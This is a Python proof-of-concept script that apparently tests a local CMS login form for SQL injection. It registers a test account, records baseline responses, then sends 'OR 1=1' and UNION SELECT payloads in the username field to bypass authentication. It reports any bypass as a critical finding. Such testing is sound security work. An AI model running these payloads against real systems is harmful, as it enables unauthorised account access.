# -*- coding: utf-8 -*-
"""Register a member, then test SQL injection login bypass"""
import requests
import sys

BASE = "http://localhost:8888"
S = requests.Session()
S.proxies = {"http": None, "https": None}
S.trust_env = False
S.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"


def sep(title):
    print("\n" + "=" * 64)
    print(f"  {title}")
    print("=" * 64)


# Step 1: Register a test member
sep("Step 1: Register a test member")
reg_url = f"{BASE}/index.php?member/register"
reg_data = {
    "username": "testuser001",
    "password": "Test123456",
    "rpassword": "Test123456",
    "checkcode": "",
}
r = S.post(reg_url, data=reg_data, timeout=10)
print(f"Register: HTTP {r.status_code}")
print(f"Response: {r.text[:200]}")

# Step 2: Verify normal login works
sep("Step 2: Verify normal login works")
login_url = f"{BASE}/index.php?member/login"

r2 = S.post(login_url, data={"username": "testuser001", "password": "Test123456", "checkcode": ""}, timeout=10)
print(f"Normal login: HTTP {r2.status_code}")
print(f"Response: {r2.text[:200]}")

normal_ok = any(kw in r2.text for kw in ["登录成功", "ucenter"])
print(f"Normal login success: {normal_ok}")

# Step 3: Test wrong user (baseline)
sep("Step 3: Baseline - wrong username")
r3 = S.post(login_url, data={"username": "nonexistent_xyz", "password": "wrong", "checkcode": ""}, timeout=10)
print(f"Wrong user: HTTP {r3.status_code}")
print(f"Response: {r3.text[:200]}")
baseline_notexist = "不存在" in r3.text
print(f"Says 'not exist': {baseline_notexist}")

# Step 4: Test wrong password for real user (baseline)
sep("Step 4: Baseline - wrong password for real user")
r4 = S.post(login_url, data={"username": "testuser001", "password": "wrongpassword", "checkcode": ""}, timeout=10)
print(f"Wrong password: HTTP {r4.status_code}")
print(f"Response: {r4.text[:200]}")
baseline_wrongpwd = "密码错误" in r4.text or "账号密码错误" in r4.text
print(f"Says 'wrong password': {baseline_wrongpwd}")

# Step 5: SQL Injection - bypass authentication
sep("Step 5: SQL INJECTION TEST")
payloads = [
    ("OR bypass (comment)", "' OR '1'='1' -- ", "anything"),
    ("OR bypass (inline)", "' OR '1'='1", "anything"),
    ("UNION bypass", "' UNION SELECT 1,1,1,'a',1,1,1,1,1,1 -- ", "anything"),
]

sqli_confirmed = False
for name, user, pwd in payloads:
    print(f"\n[*] Payload: {name}")
    print(f"    username = {user}")
    r5 = S.post(login_url, data={"username": user, "password": pwd, "checkcode": ""}, timeout=10)
    body = r5.text
    print(f"    HTTP {r5.status_code}  len={len(body)}")
    print(f"    Response: {body[:200]}")

    # If the response is DIFFERENT from "not exist" baseline, injection affected the query
    says_notexist = "不存在" in body
    says_wrongpwd = "密码错误" in body or "账号密码错误" in body
    says_success = "登录成功" in body or "ucenter" in body

    if says_success:
        print(f"    [!!!] SQL INJECTION - AUTH BYPASS SUCCESS!")
        sqli_confirmed = True
    elif says_wrongpwd and not says_notexist:
        print(f"    [!!!] SQL INJECTION CONFIRMED - bypassed username check, reached password verification!")
        sqli_confirmed = True
    elif not says_notexist and not says_wrongpwd:
        # Check for SQL errors
        sql_errs = ["SQL syntax", "sqlite3", "SQLSTATE", "unrecognized token", "near"]
        for err in sql_errs:
            if err.lower() in body.lower():
                print(f"    [!!!] SQL Error: '{err}' - INJECTION CONFIRMED!")
                sqli_confirmed = True
                break
        if not sqli_confirmed:
            print(f"    [?] Different response from baselines - needs manual review")

# Final result
sep("RESULT")
if sqli_confirmed:
    print("[!!!] VULN-01: SQL INJECTION CONFIRMED - CRITICAL")
    print("    The login form is vulnerable to SQL injection.")
    print("    Attacker can bypass authentication without valid credentials.")
else:
    print("[-] SQL injection payloads did not produce differential responses.")
    print("    The filter() function may be providing some protection via input validation,")
    print("    but the underlying code IS vulnerable (no parameterized queries).")
    print("    A more sophisticated payload may succeed.")
